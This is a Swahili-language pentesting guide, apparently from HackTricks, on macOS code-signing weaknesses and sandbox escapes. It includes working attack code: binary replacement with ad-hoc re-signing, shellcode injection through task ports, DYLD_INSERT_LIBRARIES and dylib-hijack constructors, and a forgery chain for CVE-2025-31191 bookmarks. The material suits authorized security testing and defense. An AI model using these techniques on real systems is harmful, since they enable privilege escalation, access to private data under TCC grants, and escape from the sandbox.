# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Udhaifu wa Usainishaji wa Msimbo wa macOS na Kutoroka kwenye Sandbox

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Bainari Zilizosainiwa kwa Ad-hoc

### <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

**Usainishaji wa ad-hoc** (`CS_ADHOC`) huunda sahihi ya msimbo isiyo na **mnyororo wa cheti**. Bado huhesabu heshi ya msimbo uliosainiwa, hivyo uthibitishaji unaweza kugundua marekebisho, lakini hautoi utambulisho wa msanidi programu ambao kipengele kingine kinaweza kuuthibitisha. Kubadilisha na kusaini upya kitekelezi hutokeza CodeDirectory/CDHash tofauti.<sup>[[1]](#references)[[4]](#references)</sup>

Kwenye Mac za Apple Silicon, vitekelezi vyote vinahitaji angalau sahihi ya ad-hoc. Hii inamaanisha utapata sahihi za ad-hoc kwenye zana nyingi za ukuzaji, vifurushi vya Homebrew na huduma za wahusika wengine.

### <span class="translation-source-anchor" id="why-this-matters"></span>Kwa Nini Hili Ni Muhimu

- **Hakuna utambulisho wa msainishaji unaoweza kuthibitishwa** — ukaguzi unaokubali tu njia, hali ya ad-hoc au kitambulishi kisichofungwa hauwezi kubaini ni nani aliyetengeneza bainari.
- Bainari za ad-hoc za wahusika wengine zilizo katika **nafasi zenye upendeleo maalum** (FDA, daemoni, visaidizi) ni shabaha za kipaumbele cha juu ikiwa faili yake au saraka kuu inaweza kuandikwa.
- Ukaguzi wa CDHash, hitaji lililoteuliwa au TCC unaotegemea hitaji **hutambua** ubadilishaji. Huenda sera inayotegemea njia isifanye hivyo; kagua hitaji halisi na ujaribu tena ruhusa badala ya kudhani kwamba itabaki baada ya kusaini upya.

### <span class="translation-source-anchor" id="discovery"></span>Ugunduzi

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Shambulio: Kubadilisha Bainari

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Michakato Inayoweza Kutatuliwa Hitilafu (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Taarifa za Msingi

Ruhusa ya **`com.apple.security.get-task-allow`** (au alama ya `CS_GET_TASK_ALLOW`) humruhusu kitatuzi kilichoidhinishwa kupata mlango wa kazi wa mchakato hata wakati Hardened Runtime kwa kawaida huzuia hilo. Kitatuzi kikifanikiwa kinaweza kusoma kumbukumbu, kurekebisha rejista, kuingiza msimbo na kudhibiti utekelezaji.<sup>[[3]](#references)</sup>

Hili limekusudiwa **kwa miundo ya ukuzaji pekee**. Hata hivyo, baadhi ya bainari za wahusika wengine husafirishwa zikiwa na ruhusa hii katika matoleo ya uzalishaji.

> [!CAUTION]
> Bainari ya uzalishaji iliyo na `get-task-allow` ni nyenzo yenye nguvu ya kutumiwa katika unyonyaji. `taskgated`, utambulisho wa mwitaji, sandboxing, ruhusa za kitatuzi na uidhinishaji wa Developer Tools bado huathiri ikiwa mteja fulani anaweza kupata mlango wa kazi; jaribu kwa kutumia `lldb`/`debugserver` pamoja na kichomeki kilichokusudiwa. Muunganisho ukifaulu, msimbo ulioingizwa huendeshwa kwa kutumia ruhusa, idhini za TCC na muktadha wa usalama wa lengwa.

### <span class="translation-source-anchor" id="discovery-1"></span>Ugunduzi

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Shambulio: Kuingiza Msimbo kupitia Mlango wa Kazi

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Hakuna Uthibitishaji wa Maktaba + Mazingira ya DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Uondoaji wa Uthibitishaji wa Maktaba Wakati wa Uendeshaji

Haki ya faragha **`com.apple.private.security.clear-library-validation`** haizuii uthibitishaji wa maktaba wakati mchakato unapozinduliwa. Badala yake, huuruhusu mchakato kuita `csops(..., CS_OPS_CLEAR_LV, ...)` wenyewe wakati wa uendeshaji. Kisha XNU huondoa `CS_REQUIRE_LV | CS_FORCED_LV`, mradi mwitaji ana haki hiyo na anakidhi ukaguzi wa ziada wa kidhibiti. Kwa hiyo, mchakato unaweza kuwa shabaha inayofaa ya kudungwa maktaba baada tu ya kufikia njia ya msimbo inayoondoa uthibitishaji wa maktaba.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Mchanganyiko Hatari

Wakati mfumo wa jozi una **vyote viwili**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (hupakia dylib yoyote)
- `com.apple.security.cs.allow-dyld-environment-variables` (hukubali vigezo vya mazingira vya DYLD)

Huu ni mchanganyiko wenye thamani kubwa kwa udungaji wa msimbo kwa sababu Hardened Runtime huruhusu maktaba isiyoaminika na kigezo cha mazingira cha DYLD. Muktadha wa uzinduzi bado unaweza kuondoa vigezo vya DYLD (kwa mfano, katika njia za utekelezaji zilizolindwa au zenye upendeleo), kwa hiyo thibitisha mwito halisi badala ya kudhani kuwa jozi ya haki hizi haina masharti.

### <span class="translation-source-anchor" id="discovery-2"></span>Ugunduzi

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Shambulio: Udungaji wa DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Vighairi vya Muda vya Sandbox

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Jinsi Vinavyodhoofisha Sandbox

Vighairi vya muda vya sandbox (`com.apple.security.temporary-exception.*`) hutoboa mianya kwenye App Sandbox:<sup>[[2]](#references)</sup>

| Kighairi | Kinachoruhusu |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Kuunganisha kwenye huduma za XPC/Mach za mfumo mzima |
| `temporary-exception.files.absolute-path.read-write` | Kusoma/kuandika faili nje ya kontena la programu |
| `temporary-exception.iokit-user-client-class` | Kufungua miunganisho ya mteja wa mtumiaji wa IOKit |
| `temporary-exception.shared-preference.read-only` | Kusoma mapendeleo ya programu nyingine |
| `temporary-exception.files.home-relative-path.read-write` | Kufikia njia zinazohusiana na `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Vighairi vya Mach-Lookup = Mbinu ya Kutoroka Sandbox

Isipokuwa hatari zaidi ni **mach-lookup** — huruhusu programu iliyo kwenye sandbox kuwasiliana na daemon zenye haki za juu:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Shambulio: Kutoroka kwenye sandbox kupitia Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Ukaguzi wa Kusaini Msimbo Si Uthibitishaji wa Uadilifu wa Mteja wa XPC

Huduma ya XPC inaweza kuthibitisha muunganisho kwa kutoa hali ya usaini wa msimbo kutoka kwenye tokeni yake ya ukaguzi na kukubali **binary ya jukwaa** ya Apple au mteja mwenye `CS_REQUIRE_LV`/`CS_FORCED_LV`. Majaribio haya yanaeleza faili inayotekelezeka na bendera teule za mchakato; hayathibitishi kuwa nafasi ya sasa ya anwani ina msimbo unaoaminika pekee. Utafiti kuhusu huduma za ImageCapture ulionyesha kuwa binary ya Apple inayoweza kudungwa, kama vile `/bin/ls`, ingeweza kupakia dylib ya mshambuliaji kupitia `DYLD_INSERT_LIBRARIES` na kisha kuunganisha kama mteja wa jukwaa. Ukaguzi wa ufuatiliaji wa bendera za uthibitishaji wa maktaba pia ulipitwa kabla Apple haijabadilisha huduma hiyo na kuhitaji haki yake binafsi ya uidhinishaji katika macOS 15.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Mtiririko wa Ukaguzi wa Kiusalama

1. Changanua kinyume `listener:shouldAcceptNewConnection:` (au kidhibiti sawa cha kiwango cha chini cha XPC) na utambue maamuzi yanayotegemea tu `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV`, au `CS_FORCED_LV`.
2. Orodhesha wateja waliosainiwa na Apple wanaoweza kutumia itifaki hiyo, kisha kagua Hardened Runtime na haki zao. Saini ya jukwaa pekee si ushahidi kwamba uingizaji wa DYLD umezuiwa.
3. Jaribu mgombea kwenye **muundo lengwa wa macOS**. Ikiwa dylib ya constructor itapakiwa, anzisha muunganisho wa huduma kutoka kwenye constructor hiyo ili tokeni ya ukaguzi ihusishwe na mchakato wa jukwaa unaokubaliwa.
4. Jaribu tena kila kiraka cha mtengenezaji: kuongeza bendera nyingine inayoweza kubadilishwa ya hali ya mchakato kwenye uamuzi huohuo wa uidhinishaji huenda kusiondoe mbinu ya kutumia mamlaka ya msaidizi aliyepotoshwa.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Tabia ya DYLD, sera ya AMFI na ukaguzi wa upande wa huduma hubadilika kati ya matoleo ya macOS. Kushindwa dhidi ya mfumo mwenyeji uliosasishwa kikamilifu hakuthibitishi kuwa mnyororo huohuo ulishindwa kwenye toleo lililo hatarini.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Kughushi Alamisho Zenye Wigo wa Usalama (CVE-2025-31191)

Alamisho zenye wigo wa usalama huhifadhi chaguo la mtumiaji la faili kati ya uzinduzi wa programu. Kiendelezi cha sandbox hufungwa na uzinduzi, kwa hiyo `ScopedBookmarkAgent` hukithibitisha na kuunda alamisho ya muda mrefu iliyothibitishwa kwa HMAC; programu inapowasilisha alamisho hiyo baadaye, wakala huilithibitisha na kutoa kiendelezi kipya cha sandbox. Siri ya kusaini huhifadhiwa kwenye keychain ya kuingia, na ufunguo wa kila programu hutokana na kitambulisho cha bundle.<sup>[[7]](#references)</sup>

Kwenye mifumo iliyoathiriwa, ACL ya keychain ilizuia mchakato usioaminika **kusoma** siri ya `com.apple.scopedbookmarksagent.xpc` lakini haikuzuia kuifuta. Programu iliyoathiriwa na iliyowekwa kwenye sandbox ingeweza kubadilisha kipengee hicho na kuweka siri inayojulikana pamoja na ACL inayodhibitiwa na mshambuliaji, kupata ufunguo wa HMAC mahususi kwa programu, kughushi maingizo kwenye plist ya alamisho iliyo kwenye kontena linaloweza kuandikwa, na kuiomba `ScopedBookmarkAgent` iyabadilishie viendelezi vya ufikiaji wa faili. Hili liligeuza programu yoyote iliyo kwenye sandbox inayotumia alamisho zenye wigo wa usalama kuwa njia inayowezekana ya kutoroka sandbox na kupata ufikiaji holela wa faili bila kuhitaji mwingiliano mwingine wa kichagua faili. Apple ilirekebisha tatizo hili katika masasisho ya usalama ya Machi 31, 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Uchunguzi wa Awali na Mlolongo wa Shambulio

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Mlolongo wa unyonyaji kwenye mfumo mwenyeji ulio hatarini ni:

1. Pata uwezo wa kutekeleza msimbo ndani ya programu iliyo kwenye sandbox inayotumia alamisho za kudumu zenye wigo.
2. Badilisha kipengee cha kutia sahihi cha keychain cha wakala kwa siri inayojulikana na ACL inayoruhusu ufikiaji kwa upana.
3. Kokotoa `HMAC-SHA256(key=known_secret, data=bundle_id)` na ubuni alamisho ya njia muhimu katika hifadhi ya alamisho inayoweza kuandikiwa na programu.
4. Anzisha njia ya kawaida ya programu ya kutatua alamisho ili `ScopedBookmarkAgent` irudishe kiendelezi cha sandbox.
5. Tumia ufikiaji mpya wa faili kubatilisha lengwa la utekelezaji au data lililo nje ya sandbox ambalo mtumiaji huyo anaweza kufikia.

Hii ni **mbinu ya toleo lililowekwa viraka**: itumie kuelewa mpaka wa uaminifu na kutathmini mifumo ambayo haijapokea viraka, wala usiichukulie kuwa inahusu matoleo ya sasa. Kwa majaribio ya sasa, lenga uchanganuzi wa alamisho, uhusishaji wa utambulisho, mzunguko wa maisha wa vipengee vya keychain, na tabia ya wakala ya kutumiwa vibaya kama msaidizi.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Entitlements za Apple za Faragha

### <span class="translation-source-anchor" id="what-they-are"></span>Wanavyokuwa

Entitlements zinazoanza na `com.apple.private.*` hutambulisha uwezo wa faragha. **Usihitimishe kwamba kusaini kwa ajili ya biashara, MDM au usambazaji nje ya App Store kunaruhusu matumizi yake.** Kwenye macOS, entitlements zilizozuiwa zinahitaji idhini katika wasifu wa utoaji; baadhi ya entitlements za umma za App Sandbox na Hardened Runtime hazina vizuizi. Ufunguo unaochapishwa na `codesign` ni dai, si ushahidi kwamba wasifu wa utoaji umeidhinisha matumizi yake au kwamba operesheni iliyolindwa itafaulu.<sup>[[8]](#references)</sup>

Tazama [katalogi ya entitlements hatari](macos-dangerous-entitlements.md) kwa masharti ya awali mahususi kwa kila uwezo na tofauti kati ya entitlements za upande wa kitatuzi na zile za upande wa lengwa.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Entitlements Hatari za Faragha

| Haki ya matumizi | Uwezo |
|---|---|
| `com.apple.private.tcc.manager` | Kusoma/kuandika hifadhidata nzima ya TCC |
| `com.apple.private.tcc.allow` | Kufikia huduma mahususi za TCC |
| `com.apple.private.security.no-sandbox` | Kuendesha bila sandbox |
| `com.apple.private.iokit` | Ufikiaji wa moja kwa moja wa viendeshi vya IOKit |
| `com.apple.private.kernel.\*` | Ufikiaji wa kiolesura cha kernel |
| `com.apple.private.xpc.launchd.job-label` | Kusajili/kudhibiti kazi za launchd |
| `com.apple.rootless.install` | Kuandika kwenye njia zinazolindwa na SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Ugunduzi

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Wasifu Maalum wa Sandbox (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Wanavyokuwa

Baina zinaweza kusambazwa zikiwa na **wasifu maalum wa sandbox** ulioandikwa kwa SBPL (Lugha ya Wasifu wa Seatbelt). Wasifu huu unaweza kuwa na vizuizi vingi ZAIDI au **ruhusa nyingi zaidi** kuliko Sandbox ya Programu chaguomsingi.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Ukaguzi wa Wasifu Maalum

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Njia za Maktaba Zinazoweza Kuandikiwa

### <span class="translation-source-anchor" id="what-they-are-2"></span>Wanavyokuwa

Binary inapopakia maktaba inayobadilika kutoka kwenye njia ambayo mtumiaji wa sasa anaweza **kuandika**, maktaba hiyo inaweza kubadilishwa na msimbo hasidi.

### <span class="translation-source-anchor" id="discovery-4"></span>Ugunduzi

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Shambulio: Kubadilisha Dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Apple Developer — Mwongozo wa Kutia Sahihi Msimbo](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Sanduku la Mchanga la Programu](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Haki za Programu](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (operesheni za `CS_OPS_*` na `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (kishughulikiaji cha `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Enzi Mpya ya Kutoroka kwenye Sanduku la Mchanga la macOS: Kuchunguza Eneo la Mashambulizi Lililopuuzwa na Kugundua Athari Zaidi ya 10](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Uchambuzi wa CVE-2025-31191: Kukwepa sandbox ya macOS kwa kutumia alamisho zenye upeo wa usalama](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Ndani ya Uwekaji Saini wa Msimbo: Wasifu wa Utoaji](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
